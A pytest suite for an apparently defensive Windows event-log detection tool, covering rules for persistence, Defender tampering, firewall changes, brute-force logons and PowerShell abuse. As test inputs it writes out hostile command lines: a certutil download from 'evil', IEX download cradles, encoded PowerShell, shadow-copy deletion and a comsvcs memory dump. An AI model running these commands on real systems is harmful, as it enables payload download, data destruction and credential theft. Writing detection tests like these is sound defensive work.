"""windanal.detect.rules: one firing and one non-firing case per rule (docs/detections.md)."""

from __future__ import annotations

import pandas as pd
import pytest
from detect_helpers import BASE, DET, by_rule, ev, logon, make_ctx, proc, ps_block, sec, sig_item, snap

from windanal.allowlist import Allowlist, EventRule
from windanal.detect import rules

SCM = "Service Control Manager"
WMI = "Microsoft-Windows-WMI-Activity"
DEF = "Microsoft-Windows-Windows Defender"
FW = "Microsoft-Windows-Windows Firewall With Advanced Security"
DEF_CH = "Microsoft-Windows-Windows Defender/Operational"
SYS = "System"


# ---------------------------------------------------------------------------------------------
# integrity
# ---------------------------------------------------------------------------------------------
def test_log_cleared_fires_and_ignores_suppress_events():
    cleared = ev(DET, "Security", "Microsoft-Windows-Eventlog", 1102, {"SubjectUserName": "mallory"})
    al = Allowlist(events=[EventRule(provider="Microsoft-Windows-Eventlog")])
    ctx = make_ctx([cleared], allowlist=al)
    assert ctx.events["allowlisted"].all()  # the allowlist does match this event ...
    (f,) = rules.log_cleared(ctx)  # ... but tampering must still surface
    assert f.rule == "log_cleared" and f.severity == "high" and f.entity == "Security" and "mallory" in f.why
    assert f.attack == ["T1070.001"]


def test_log_cleared_not_fired_for_ordinary_events():
    assert rules.log_cleared(make_ctx([sec(DET, 4634, {"TargetUserName": "a"}), logon(DET)])) == []


# ---------------------------------------------------------------------------------------------
# persistence / services
# ---------------------------------------------------------------------------------------------
def _svc(name: str, path: str):
    return ev(DET, SYS, SCM, 7045, {"ServiceName": name, "ImagePath": path})


@pytest.mark.parametrize(("path", "sig", "severity"), [
    (r"C:\Program Files\Foo\foo.exe", "Valid", "low"),
    (r"C:\Users\bob\AppData\Local\Temp\x.exe", "NotSigned", "high"),
    (r"C:\Users\bob\AppData\Local\Temp\x.exe", None, "high"),  # user-writable, signature unknown
    (r"C:\Windows\System32\cmd.exe /c powershell -enc AAAA", "Valid", "high"),  # LOLBin in ImagePath
    (r"C:\Program Files\Foo\foo.exe", "NotSigned", "medium"),  # unsigned alone
    (r"C:\Program Files\Foo\foo.exe", None, "medium"),  # unknown signature
    (r"C:\Users\bob\AppData\Local\Foo\foo.exe", "Valid", "medium"),  # signed but user-writable
])
def test_new_service_grading(path, sig, severity):
    items = [sig_item(path.split(" /c")[0], sig)] if sig else []
    ctx = make_ctx([_svc("Svc", path)], snapshots={"signatures": snap(*items)})
    (f,) = rules.new_services(ctx)
    assert f.rule == "new_service" and f.entity == "Svc" and f.severity == severity
    assert f.attack == ["T1543.003"]


def test_new_service_no_events_no_finding():
    assert rules.new_services(make_ctx([logon(DET)])) == []


def _task(name: str, content: str = "", ts: str = DET, event_id: int = 4698):
    return sec(ts, event_id, {"TaskName": name, "TaskContent": content, "SubjectUserName": "alice"})


@pytest.mark.parametrize(("name", "content", "severity"), [
    ("\\Backup", r"<Exec><Command>C:\Program Files\App\backup.exe</Command></Exec>", "medium"),
    ("\\Evil", "<Command>powershell.exe -enc AAAAAAAAAAAAAAAAAAAAAAAAAAAA</Command>", "high"),
    ("\\Evil2", r"<Command>C:\Users\bob\Downloads\x.exe</Command>", "high"),
    ("\\Microsoft\\Windows\\Update\\Scan", r"<Command>C:\Windows\System32\usoclient.exe</Command>", "info"),
])
def test_new_scheduled_task_grading(name, content, severity):
    (f,) = rules.new_scheduled_tasks(make_ctx([_task(name, content)]))
    assert f.rule == "new_scheduled_task" and f.entity == name and f.severity == severity


def test_new_scheduled_task_deleted_within_24h_is_noted_but_not_raised():
    quick = make_ctx([_task("\\T", "x"), _task("\\T", ts="2026-12-13T20:00:00Z", event_id=4699)])
    (f,) = rules.new_scheduled_tasks(quick)
    assert f.severity == "medium" and "deleted again within 24 h" in f.why
    slow = make_ctx([_task("\\T", "x"), _task("\\T", ts="2026-12-14T11:00:00Z", event_id=4699)])
    assert "deleted" not in rules.new_scheduled_tasks(slow)[0].why


def test_new_scheduled_task_judges_the_action_not_the_xml_namespace():
    # Windows' per-user tips tasks: COM handler, XML namespace URL, deleted minutes later
    xml = ('<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/'
           '2004/02/mit/task"><Actions Context="Author"><ComHandler><ClassId>{F47D8C53-0B74-4A66-959D-367710AB1F84}'
           '</ClassId></ComHandler></Actions></Task>')
    name = "\\SoftLanding\\S-1-5-21-1-2-3-1001\\ActionCenterTriggerTask-1"
    (f,) = rules.new_scheduled_tasks(make_ctx([_task(name, xml), _task(name, ts="2026-12-13T10:05:00Z", event_id=4699)]))
    assert f.severity == "info" and f.indicators[0]["name"] == "deleted again within 24 h"
    third = xml.replace("<ComHandler><ClassId>{F47D8C53-0B74-4A66-959D-367710AB1F84}</ClassId></ComHandler>",
                        "<Exec><Command>C:\\Program Files\\Vendor\\update.exe</Command><Arguments>/silent "
                        "/url https://vendor.example/u</Arguments></Exec>")
    (g,) = rules.new_scheduled_tasks(make_ctx([_task("\\VendorUpdate", third)]))
    assert g.severity == "high"  # an URL in the *arguments* still counts


def test_new_scheduled_task_no_creation_no_finding():
    assert rules.new_scheduled_tasks(make_ctx([_task("\\T", event_id=4699)])) == []


def _wmi_5861(consumer: str, ts: str = DET):
    return ev(ts, "Microsoft-Windows-WMI-Activity/Operational", WMI, 5861, {"ESS": "f", "CONSUMER": consumer})


def test_wmi_persistence_event_path():
    custom = r'CommandLineEventConsumer.Name="Evil"'
    (f,) = rules.wmi_persistence(make_ctx([_wmi_5861(custom)]))
    assert f.rule == "wmi_persistence" and f.severity == "high" and "Evil" in f.entity
    for default in ('NTEventLogEventConsumer.Name="SCM Event Log Consumer"', 'NTEventLogEventConsumer.Name="BVTConsumer"'):
        assert rules.wmi_persistence(make_ctx([_wmi_5861(default)])) == []
    temp = ev(DET, "Microsoft-Windows-WMI-Activity/Operational", WMI, 5860, {"Query": "SELECT 1"})
    assert rules.wmi_persistence(make_ctx([temp])) == []  # 5860 temporary subscriptions are benign


def test_wmi_persistence_snapshot_path():
    def consumer(name, cls):
        return {"kind": "consumer", "name": name, "class": cls, "command": "cmd.exe /c x"}
    ctx = make_ctx(snapshots={"wmi_subscriptions": snap(
        consumer("Evil", "CommandLineEventConsumer"), consumer("SCM Event Log Consumer", "CommandLineEventConsumer"),
        consumer("BVTConsumer", "ActiveScriptEventConsumer"), consumer("Logger", "NTEventLogEventConsumer"),
        {"kind": "filter", "name": "F", "class": "__EventFilter"})})
    out = rules.wmi_persistence(ctx)
    assert [f.entity for f in out] == ["Evil"] and out[0].severity == "high"


def test_snapshot_persistence_autorun_grading():
    disc = r"C:\Users\bob\AppData\Local\Discord\Update.exe"
    evil = r"C:\Users\bob\AppData\Roaming\evil.exe"
    gone = r"C:\Users\bob\AppData\Roaming\gone.exe"
    unsigned = r"C:\Program Files\Foo\foo.exe"
    fine = r"C:\Program Files\Ok\ok.exe"
    runs = [{"name": n, "location": "HKCU Run", "command": c} for n, c in (
        ("Discord", f'"{disc}" --start'), ("Evil", evil), ("Gone", gone), ("Foo", unsigned), ("Ok", fine))]
    sigs = snap(sig_item(disc, "Valid"), sig_item(evil, "NotSigned"), sig_item(gone, "Valid", exists=False),
                sig_item(unsigned, "NotSigned"), sig_item(fine, "Valid"))
    ctx = make_ctx(snapshots={"autoruns": snap(*runs), "signatures": sigs})
    out = {f.entity: f.severity for f in rules.snapshot_persistence(ctx)}
    assert out == {"Discord": "low", "Evil": "high", "Gone": "info", "Foo": "medium"}  # "Ok" produces no finding


def test_snapshot_persistence_script_host_autorun_is_medium():
    run = {"name": "P", "location": "HKCU Run", "command": r"C:\Windows\System32\cmd.exe /c powershell -w hidden"}
    (f,) = by_rule(rules.snapshot_persistence(make_ctx(snapshots={"autoruns": snap(run)})), "suspicious_autorun")
    assert f.severity == "medium"  # single reason (script host)


def test_snapshot_persistence_services():
    bad = r"C:\Users\bob\AppData\Local\Temp\svc.exe"
    ok = r"C:\Program Files\Ok\ok.exe"
    svcs = [{"name": "Bad", "path": bad, "start_mode": "Auto"}, {"name": "Manual", "path": bad, "start_mode": "Manual"},
            {"name": "Ok", "path": ok, "start_mode": "Auto"}]
    ctx = make_ctx(snapshots={"services": snap(*svcs), "signatures": snap(sig_item(bad, "NotSigned"), sig_item(ok))})
    out = by_rule(rules.snapshot_persistence(ctx), "suspicious_service")
    assert [(f.entity, f.severity) for f in out] == [("Bad", "high")]


# ---------------------------------------------------------------------------------------------
# security product / firewall
# ---------------------------------------------------------------------------------------------
def _def(event_id: int, data: dict, ts: str = DET):
    return ev(ts, DEF_CH, DEF, event_id, data)


RTP_OFF = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1"
BENIGN_CFG = r"HKLM\SOFTWARE\Microsoft\Windows Defender\Signature Updates\Foo = 0x1"


def test_defender_events():
    ctx = make_ctx([
        _def(1116, {"Threat Name": "Trojan:Win32/X"}), _def(1116, {"Threat Name": "Trojan:Win32/X"}),
        _def(5001, {}),
        _def(5007, {"New Value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Temp = 0x0"}),
        _def(5007, {"New Value": RTP_OFF}),
        _def(5013, {"Changed Type": "x", "Value": "y"}),
        _def(5007, {"New Value": BENIGN_CFG}),
        _def(3002, {"Feature Name": "Behavior Monitoring", "Error Code": "0x1"}),
    ])
    out = rules.defender(ctx)
    det = by_rule(out, "av_detection")
    assert len(det) == 1 and det[0].severity == "high" and det[0].count == 2 and det[0].entity == "Trojan:Win32/X"
    assert [f.severity for f in by_rule(out, "av_disabled")] == ["high"]
    assert [f.severity for f in by_rule(out, "av_feature_failure")] == ["medium"]
    cfg = {f.title: f.severity for f in by_rule(out, "av_config_change")}
    assert cfg == {"Defender exclusion added": "high", "Defender protection disabled via configuration": "high",
                   "Tamper protection blocked a Defender change": "medium"}


def test_defender_quiet_when_nothing_wrong():
    snaps = {"defender_status": snap({"realtime_enabled": True, "antivirus_enabled": True,
                                      "exclusion_path": [], "exclusion_process": []})}
    assert rules.defender(make_ctx([_def(5007, {"New Value": BENIGN_CFG})], snapshots=snaps)) == []


def test_defender_snapshot_status_and_exclusions():
    off = snap({"realtime_enabled": False, "antivirus_enabled": True})
    (f,) = rules.defender(make_ctx(snapshots={"defender_status": off}))
    assert f.rule == "av_disabled" and f.severity == "high"
    for excl, sev in (([r"C:\Users\bob\Downloads\x.exe"], "high"), (["C:\\"], "high"), ([r"C:\Tools"], "medium")):
        s = snap({"realtime_enabled": True, "antivirus_enabled": True, "exclusion_path": excl})
        (f,) = rules.defender(make_ctx(snapshots={"defender_status": s}))
        assert f.rule == "av_exclusions_present" and f.severity == sev, excl


def test_defender_exclusion_of_user_folder_without_trailing_backslash_is_high():
    s = snap({"realtime_enabled": True, "antivirus_enabled": True, "exclusion_path": [r"C:\Users\bob\Downloads"]})
    (f,) = rules.defender(make_ctx(snapshots={"defender_status": s}))
    assert f.severity == "high"


def _fw(event_id: int, data: dict):
    return ev(DET, "Microsoft-Windows-Windows Firewall With Advanced Security/Firewall", FW, event_id, data)


def test_firewall_profile_disabled_event():
    off = _fw(2003, {"SettingType": "1", "SettingValue": "00000000", "Profile": "Public"})
    (f,) = rules.firewall(make_ctx([off]))
    assert f.rule == "firewall_disabled" and f.severity == "high"
    on = _fw(2003, {"SettingType": "1", "SettingValue": "01000000"})  # little-endian 1 = enabled
    other = _fw(2003, {"SettingType": "2", "SettingValue": "00000000"})  # another setting
    assert rules.firewall(make_ctx([on, other])) == []


@pytest.mark.parametrize(("app", "modifier", "ports", "severity"), [
    (r"C:\Users\bob\Downloads\x.exe", r"C:\Windows\System32\netsh.exe", "*", "high"),
    (r"C:\Users\bob\Downloads\x.exe", r"C:\Program Files\App\setup.exe", "*", "medium"),
    (r"C:\Program Files\App\a.exe", r"C:\Windows\System32\netsh.exe", "*", "medium"),
    (None, r"C:\Program Files\App\setup.exe", "4444", "medium"),
    (r"C:\Program Files\App\a.exe", r"C:\Program Files\App\setup.exe", "*", None),
])
def test_firewall_inbound_allow(app, modifier, ports, severity):
    d = {"RuleName": "r", "Direction": "1", "Action": "3", "ModifyingApplication": modifier, "LocalPorts": ports}
    if app:
        d["ApplicationPath"] = app
    out = rules.firewall(make_ctx([_fw(2004, d)]))
    if severity is None:
        assert out == []
    else:
        (f,) = out
        assert f.rule == "firewall_inbound_allow" and f.severity == severity


def test_firewall_outbound_or_block_rules_ignored():
    base = {"RuleName": "r", "ApplicationPath": r"C:\Users\bob\Downloads\x.exe", "LocalPorts": "*"}
    ctx = make_ctx([_fw(2004, {**base, "Direction": "2", "Action": "3"}), _fw(2004, {**base, "Direction": "1", "Action": "2"})])
    assert rules.firewall(ctx) == []


def test_firewall_snapshots():
    bad = r"C:\Users\bob\AppData\Local\Temp\l.exe"
    tcp = [{"state": "Listen", "local_address": "0.0.0.0", "local_port": 4444, "process_name": "l.exe", "process_path": bad},
           {"state": "Listen", "local_address": "127.0.0.1", "local_port": 80, "process_name": "l.exe", "process_path": bad},
           {"state": "Established", "local_address": "0.0.0.0", "local_port": 1, "process_name": "l.exe", "process_path": bad}]
    profiles = snap({"name": "Public", "enabled": False}, {"name": "Domain", "enabled": True})
    ctx = make_ctx(snapshots={"firewall_profiles": profiles,
                              "tcp_connections": snap(*tcp), "signatures": snap(sig_item(bad, "NotSigned"))})
    out = rules.firewall(ctx)
    assert [(f.rule, f.entity, f.severity) for f in out] == [("firewall_disabled", "Public", "high"),
                                                              ("suspicious_listener", "l.exe:4444", "high")]


# ---------------------------------------------------------------------------------------------
# authentication
# ---------------------------------------------------------------------------------------------
def _fails(n: int, spacing_s: int, ip: str = "203.0.113.9", start: str = DET):
    t0 = pd.Timestamp(start)
    return [logon(t0 + pd.Timedelta(seconds=i * spacing_s), ip=ip, ok=False, user=f"u{i % 3}") for i in range(n)]


def test_brute_force_threshold_and_window():
    (f,) = rules.brute_force(make_ctx(_fails(10, 30)))
    assert f.rule == "brute_force" and f.severity == "high" and f.entity == "203.0.113.9" and f.count == 10
    assert f.title == "Repeated failed logons"
    assert rules.brute_force(make_ctx(_fails(9, 30))) == []  # below threshold
    assert rules.brute_force(make_ctx(_fails(10, 120))) == []  # 18 min span: never 10 within 10 min


def test_brute_force_followed_by_success_and_other_sources_not_mixed():
    events = [*_fails(10, 30), logon("2026-12-13T10:20:00Z", ip="203.0.113.9"), logon("2026-12-13T10:21:00Z", ip="198.51.100.1")]
    (f,) = rules.brute_force(make_ctx(events))
    assert f.title.endswith("followed by success")
    split = [*_fails(6, 30, ip="1.1.1.1"), *_fails(6, 30, ip="2.2.2.2")]
    assert rules.brute_force(make_ctx(split)) == []  # 12 failures but only 6 per source


def test_account_lockout():
    lock = sec(DET, 4740, {"TargetUserName": "bob", "SubjectUserName": "dc"})
    (f,) = rules.brute_force(make_ctx([lock]))
    assert (f.rule, f.severity, f.entity) == ("account_lockout", "medium", "bob")


def test_account_changes():
    grp = {"MemberName": "CN=bob", "SubjectUserName": "admin"}
    ctx = make_ctx([
        sec(DET, 4720, {"TargetUserName": "newuser", "SubjectUserName": "admin"}),
        sec(DET, 4732, {**grp, "TargetSid": "S-1-5-32-544"}),
        sec(DET, 4732, {**grp, "TargetSid": "S-1-5-32-555"}),
        sec(DET, 4732, {**grp, "TargetSid": "S-1-5-32-545"}),  # Users: not privileged
        sec(DET, 4722, {"TargetUserName": "Administrator", "TargetSid": "S-1-5-21-1-2-3-500"}),
        sec(DET, 4722, {"TargetUserName": "bob", "TargetSid": "S-1-5-21-1-2-3-1001"}),
    ])
    out = rules.account_changes(ctx)
    assert [(f.rule, f.severity) for f in out] == [
        ("account_created", "medium"), ("privileged_group_add", "high"), ("privileged_group_add", "medium"),
        ("account_enabled", "high"), ("account_enabled", "low")]


def test_account_changes_quiet():
    quiet = make_ctx([sec(DET, 4634, {"TargetUserName": "a"}), sec(DET, 4732, {"TargetSid": "S-1-5-32-545"})])
    assert rules.account_changes(quiet) == []


# ---------------------------------------------------------------------------------------------
# PowerShell
# ---------------------------------------------------------------------------------------------
PSX = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
B64 = "A" * 40


def _psproc(cmd: str, ts: str = DET):
    return proc(ts, PSX, parent=r"C:\Windows\explorer.exe", cmdline=cmd)


@pytest.mark.parametrize(("cmd", "severity"), [
    (f"powershell.exe -NoP -enc {B64}", "high"),  # strong: encoded command
    ("powershell.exe -c \"IEX (New-Object Net.WebClient).DownloadString('http://x/a')\"", "high"),  # cradle + IEX
    ("powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\x\\a.ps1", "medium"),  # two weak
    ("powershell.exe -c \"(New-Object Net.WebClient).DownloadString('http://x/a')\"", "medium"),  # cradle alone
    ("powershell.exe -c \"IEX $x\"", "low"),  # one weak
    ("powershell.exe -w hidden -ExecutionPolicy Bypass -c \"[Convert]::FromBase64String($x)\"", "high"),  # three weak
])
def test_suspicious_powershell_severity(cmd, severity):
    (f,) = rules.suspicious_powershell(make_ctx([_psproc(cmd)]))
    assert f.rule == "suspicious_powershell" and f.severity == severity and f.category == "scripting"


def test_ps_ep_abbreviation_counts_as_execution_policy_bypass():
    (f,) = rules.suspicious_powershell(make_ctx([_psproc("powershell.exe -w hidden -ep bypass -File C:\\x\\a.ps1")]))
    assert f.severity == "medium"


def test_suspicious_powershell_clean_commands_no_finding():
    assert rules.suspicious_powershell(make_ctx([_psproc("powershell.exe -NoProfile -Command Get-Date")])) == []


def test_ps_cmdletization_warning_is_dropped_entirely():
    block = ps_block(DET, "function Get-X { $__cmdletization_x = 1; Invoke-Foo }", level=3)
    assert rules.suspicious_powershell(make_ctx([block])) == []


def test_ps_autoflagged_blocks_roll_up_into_one_info_finding():
    blocks = [ps_block(DET, "Invoke-Thing -a 1", level=3, sbid="a"),
              ps_block("2026-12-13T11:00:00Z", "Invoke-Other", level=3, sbid="b"),
              ps_block(DET, "Invoke-Thing2", level=4, sbid="c")]  # level 4 without indicators: ignored
    (f,) = rules.suspicious_powershell(make_ctx(blocks))
    assert f.rule == "powershell_autoflagged" and f.severity == "info" and f.count == 2


def test_ps_warning_with_indicator_is_not_autoflagged_and_stays_low():
    (f,) = rules.suspicious_powershell(make_ctx([ps_block(DET, "IEX $x", level=3)]))
    assert f.rule == "suspicious_powershell" and f.severity == "low"  # the warning never raises severity by itself


def test_ps_same_shape_different_arguments_is_one_finding():
    base = "powershell.exe -NoLogo -WindowStyle Hidden -Command Get-AppxPackage -Name "
    out = rules.suspicious_powershell(make_ctx([_psproc(base + "alpha"), _psproc(base + "beta", "2026-12-13T11:00:00Z")]))
    assert len(out) == 1 and out[0].count == 2
    assert "2 distinct command lines" in out[0].why
    assert out[0].entity == "powershell -nologo -windowstyle hidden -command get-appxpackage"  # shape, not command text


def test_ps_shape_for_file_ends_in_script_name():
    c1 = "pwsh -w hidden -File C:\\a\\y.ps1 -x 1"
    c2 = "pwsh -w hidden -File D:\\b\\y.ps1 -x 2"
    (f,) = rules.suspicious_powershell(make_ctx([_psproc(c1), _psproc(c2, "2026-12-13T11:00:00Z")]))
    assert f.entity.endswith("-file y.ps1") and f.count == 2


def test_ps_two_distinct_download_cradles_are_not_merged():
    mk = "powershell.exe -c \"(New-Object Net.WebClient).DownloadString('http://{}/x')\""
    ctx = make_ctx([_psproc(mk.format("a.example")), _psproc(mk.format("b.example"), "2026-12-13T11:00:00Z")])
    out = rules.suspicious_powershell(ctx)
    assert len(out) == 2
    assert all(f.entity.startswith("powershell.exe -c") for f in out)  # ungrouped: text prefix


def test_ps_multipart_script_block_is_one_finding():
    parts = [ps_block(DET, "$a = [Convert]::FromBase64String($x)", level=5, sbid="blk", part=1),
             ps_block("2026-12-13T10:00:01Z", "Invoke-Expression $a", level=5, sbid="blk", part=2)]
    (f,) = rules.suspicious_powershell(make_ctx(parts))
    assert f.count == 2
    other = [ps_block(DET, "$a = [Convert]::FromBase64String($x)", level=5, sbid="b1", part=1),
             ps_block(DET, "Invoke-Expression $a", level=5, sbid="b2", part=1)]
    assert len(rules.suspicious_powershell(make_ctx(other))) == 2  # different blocks stay separate


def test_ps_only_powershell_processes_count_not_text_that_mentions_the_indicators():
    grep = proc(DET, r"C:\Program Files\Git\usr\bin\grep.exe", parent=r"C:\Program Files\Git\bin\bash.exe",
                cmdline=r'grep -n "Invoke-Expression\|iex \|-EncodedCommand" collector\x.ps1')
    py = proc(DET, r"C:\Python312\python.exe", parent=r"C:\Windows\explorer.exe",
              cmdline="python -c \"print('powershell -enc " + B64 + " mimikatz')\"")
    cmd = proc(DET, r"C:\Windows\System32\cmd.exe", parent=r"C:\Windows\explorer.exe", cmdline=f"cmd /c powershell -enc {B64}")
    assert rules.suspicious_powershell(make_ctx([grep, py, cmd])) == []  # cmd's child powershell has its own event
    shell_run = ev(DET, "Microsoft-Windows-Shell-Core/Operational", "Microsoft-Windows-Shell-Core", 9707,
                   {"Command": f"powershell -w hidden -enc {B64}"})
    (f,) = rules.suspicious_powershell(make_ctx([shell_run]))
    assert f.severity == "high"  # a Run-key command that *is* PowerShell, without .exe


def test_ps_module_manifests_and_powershell_own_modules_are_not_execution():
    manifest = ps_block(DET, "@{\n GUID = \"1DA87E53\"\n Author = \"PowerShell\"\n ModuleVersion = \"7.0\"\n"
                             " CmdletsToExport = 'Invoke-Expression', 'Invoke-RestMethod'\n}", level=5, sbid="m")
    own = ps_block(DET, "function Get-X { Invoke-RestMethod $u | Invoke-Expression }", level=5, sbid="o")
    own["data"]["Path"] = r"C:\Program Files\PowerShell\7\Modules\Microsoft.PowerShell.Utility\x.psm1"
    mine = ps_block(DET, "function Get-X { Invoke-RestMethod $u | Invoke-Expression }", level=5, sbid="u")
    mine["data"]["Path"] = r"C:\Users\alice\Downloads\x.ps1"
    (f,) = rules.suspicious_powershell(make_ctx([manifest, own, mine]))
    assert f.severity == "high" and f.count == 1


# ---------------------------------------------------------------------------------------------
# LOLBins / Office
# ---------------------------------------------------------------------------------------------
@pytest.mark.parametrize(("exe", "args", "severity"), [
    ("certutil.exe", "-urlcache -f http://evil/a.exe a.exe", "high"),
    ("wmic.exe", "process call create calc.exe", "medium"),
    ("schtasks.exe", "/create /tn x /tr y", "medium"),
    ("vssadmin.exe", "delete shadows /all", "high"),
    ("rundll32.exe", "comsvcs.dll, MiniDump 624 x.dmp full", "high"),
])
def test_lolbin_fires(exe, args, severity):
    ctx = make_ctx([proc(DET, rf"C:\Windows\System32\{exe}", cmdline=f"{exe} {args}")])
    (f,) = rules.lolbins(ctx)
    assert f.rule == "lolbin" and f.severity == severity


@pytest.mark.parametrize(("exe", "args"), [("certutil.exe", "-hashfile a.exe SHA256"), ("schtasks.exe", "/query"),
                                           ("rundll32.exe", "shell32.dll,Control_RunDLL")])
def test_lolbin_benign_arguments_do_not_fire(exe, args):
    assert rules.lolbins(make_ctx([proc(DET, rf"C:\Windows\System32\{exe}", cmdline=f"{exe} {args}")])) == []


def test_office_spawns_shell():
    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    (f,) = rules.office_spawns_shell(make_ctx([proc(DET, r"C:\Windows\System32\cmd.exe", parent=word)]))
    assert f.rule == "office_spawns_shell" and f.severity == "high" and f.entity == "winword.exe → cmd.exe"
    quiet = make_ctx([proc(DET, r"C:\Windows\System32\cmd.exe", parent=r"C:\Windows\explorer.exe"),
                      proc(DET, r"C:\Program Files\Google\chrome.exe", parent=word)])
    assert rules.office_spawns_shell(quiet) == []


# ---------------------------------------------------------------------------------------------
# health / devices
# ---------------------------------------------------------------------------------------------
def _crash(app: str, ts: str):
    return ev(ts, "Application", "Application Error", 1000, {"AppName": app}, level=4)


def test_health_bugcheck_and_unexpected_shutdown_clustering():
    bug = ev(DET, SYS, "Microsoft-Windows-WER-SystemErrorReporting", 1001, {"param1": "0x0000009f"})
    one = ev("2026-12-12T01:00:00Z", SYS, "EventLog", 6008)
    pair = [ev("2026-12-13T12:00:00Z", SYS, "EventLog", 6008), ev("2026-12-13T20:00:00Z", SYS, "EventLog", 6008)]
    out = rules.health(make_ctx([bug, one, *pair]))
    assert [f.severity for f in by_rule(out, "bugcheck")] == ["medium"]
    assert [(f.severity, f.count) for f in by_rule(out, "unexpected_shutdown")] == [("low", 1), ("medium", 2)]


def test_health_quiet():
    assert rules.health(make_ctx([ev(DET, SYS, "EventLog", 6005)])) == []


def test_new_error_source_and_crashing_app():
    errs = [ev(f"2026-12-13T10:0{i}:00Z", "System", "NewProv", 7, level=2) for i in range(5)]
    old = [ev(BASE, "System", "OldProv", 7, level=2), ev(DET, "System", "OldProv", 7, level=2)]
    one = [ev(DET, "System", "OneOff", 8, level=2)]
    crashes = [_crash("bad.exe", f"2026-12-13T1{i}:00:00Z") for i in range(3)]
    twice = [_crash("two.exe", f"2026-12-13T1{i}:00:00Z") for i in range(2)]
    known = [_crash("known.exe", BASE), *[_crash("known.exe", f"2026-12-13T1{i}:00:00Z") for i in range(3)]]
    ctx = make_ctx([*errs, *old, *one, *crashes, *twice, *known], oldest={"System": BASE, "Application": BASE})
    out = rules.health(ctx)
    assert {(f.entity, f.severity) for f in by_rule(out, "new_error_source")} == {("NewProv", "low"), ("OneOff", "info")}
    assert [f.entity for f in by_rule(out, "new_crashing_app")] == ["bad.exe"]


def test_devices_and_drivers():
    pnp = "Microsoft-Windows-Kernel-PnP"
    ch = "Microsoft-Windows-Kernel-PnP/Configuration"
    ctx = make_ctx([
        ev(DET, ch, pnp, 410, {"DeviceInstanceId": r"USB\VID_1&PID_2\A"}),
        ev(DET, ch, pnp, 410, {"DeviceInstanceId": r"USBSTOR\DISK&VEN_X&PROD_Y\B"}),
        ev(BASE, ch, pnp, 410, {"DeviceInstanceId": r"USB\VID_9&PID_9\OLD"}),
        ev(DET, ch, pnp, 410, {"DeviceInstanceId": r"USB\VID_9&PID_9\OLD"}),
        ev(DET, SYS, "Microsoft-Windows-UserPnp", 20003, {"ServiceName": "drv", "DriverFileName": "drv.sys"}),
        ev(BASE, SYS, "Microsoft-Windows-UserPnp", 20003, {"ServiceName": "olddrv", "DriverFileName": "old.sys"}),
    ])
    out = rules.devices_and_drivers(ctx)
    dev = {f.entity: f.severity for f in by_rule(out, "new_device")}
    assert dev == {r"USB\VID_1&PID_2\A": "info", r"USBSTOR\DISK&VEN_X&PROD_Y\B": "low"}
    (drv,) = by_rule(out, "driver_install")
    assert drv.severity == "low" and drv.entity == "drv.sys"


def test_devices_and_drivers_quiet():
    assert rules.devices_and_drivers(make_ctx([ev(DET, SYS, "EventLog", 6005)])) == []


def test_brute_force_local_failures_are_keyed_by_process_and_graded_by_who_asked():
    edge = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
    t0 = pd.Timestamp(DET)
    fails = [sec(t0 + pd.Timedelta(seconds=10 * i), 4625,
                 {"LogonType": "2", "ProcessName": edge, "Status": "0xc000006d", "SubStatus": "0xc000006a"})
             for i in range(12)]
    (f,) = rules.brute_force(make_ctx(fails))
    assert (f.severity, f.entity, f.title) == ("low", "msedge.exe (local)", "msedge.exe password/PIN prompts failed repeatedly")
    assert "msedge.exe asked for a Windows password or PIN 12 times" in f.why and "(wrong password)" in f.why
    # the lock screen / UAC: someone typing at this PC
    lock = [sec(t0 + pd.Timedelta(seconds=10 * i), 4625,
                {"LogonType": "2", "ProcessName": r"C:\Windows\System32\svchost.exe", "Status": "0xc000006d",
                 "SubStatus": "0xc000006a"}) for i in range(12)]
    (g,) = rules.brute_force(make_ctx(lock))
    assert (g.severity, g.title) == ("medium", "Repeated failed sign-ins at this PC")
    # a remote source in the same burst is still keyed (and graded) on its own
    (r,) = rules.brute_force(make_ctx(_fails(10, 30)))
    assert r.severity == "high" and "203.0.113.9" == r.entity


def test_new_service_resolves_systemroot_image_with_arguments():
    path = r"%SystemRoot%\System32\DriverStore\FileRepository\nv.inf_amd64_0123456789abcdef\NvC.exe -arg <ExeDir>\a.txt"
    real = r"C:\WINDOWS\System32\DriverStore\FileRepository\nv.inf_amd64_0123456789abcdef\NvC.exe"
    ctx = make_ctx([_svc("NvSvc", path)], snapshots={"signatures": snap(sig_item(real, "Valid"))})
    (f,) = rules.new_services(ctx)
    assert f.severity == "low" and "signed by" in f.why


def test_new_service_unknown_signature_says_why():
    (f,) = rules.new_services(make_ctx([_svc("Svc", r"C:\Program Files\Foo\foo.exe")]))
    assert f.severity == "medium" and "signature not verified" in f.why


def test_new_devices_in_a_burst_are_one_finding():
    pnp, ch = "Microsoft-Windows-Kernel-PnP", "Microsoft-Windows-Kernel-PnP/Configuration"
    t0 = pd.Timestamp(DET)
    events = [ev(t0 + pd.Timedelta(minutes=2 * i), ch, pnp, 410, {"DeviceInstanceId": rf"SWD\MMDEVAPI\dev{i}"})
              for i in range(5)]
    events.append(ev(t0 + pd.Timedelta(minutes=3), ch, pnp, 410, {"DeviceInstanceId": r"USBSTOR\DISK&VEN_X\S"}))
    events.append(ev(t0 + pd.Timedelta(hours=3), ch, pnp, 410, {"DeviceInstanceId": r"USB\VID_1&PID_2\LATER"}))
    events.append(ev(BASE, ch, pnp, 410, {"DeviceInstanceId": r"USB\VID_9&PID_9\OLD"}))  # the log covers the baseline
    out = by_rule(rules.devices_and_drivers(make_ctx(events)), "new_device")
    titles = sorted(f.title for f in out)
    assert titles == ["5 new devices appeared together", "New device connected", "New device connected (USB storage)"]
    (b,) = [f for f in out if f.title.startswith("5 ")]
    assert b.severity == "info" and b.entity.endswith("(+4 more)")


def test_defender_detection_reports_remediation():
    det = {"Threat Name": "Trojan:Win32/Y", "Path": r"CmdLine:_C:\x\bash.exe -c something"}
    done = _def(1117, {**det, "Action Name": "Remove", "Error Code": "0x00000000"})
    (f,) = by_rule(rules.defender(make_ctx([_def(1116, det), done])), "av_detection")
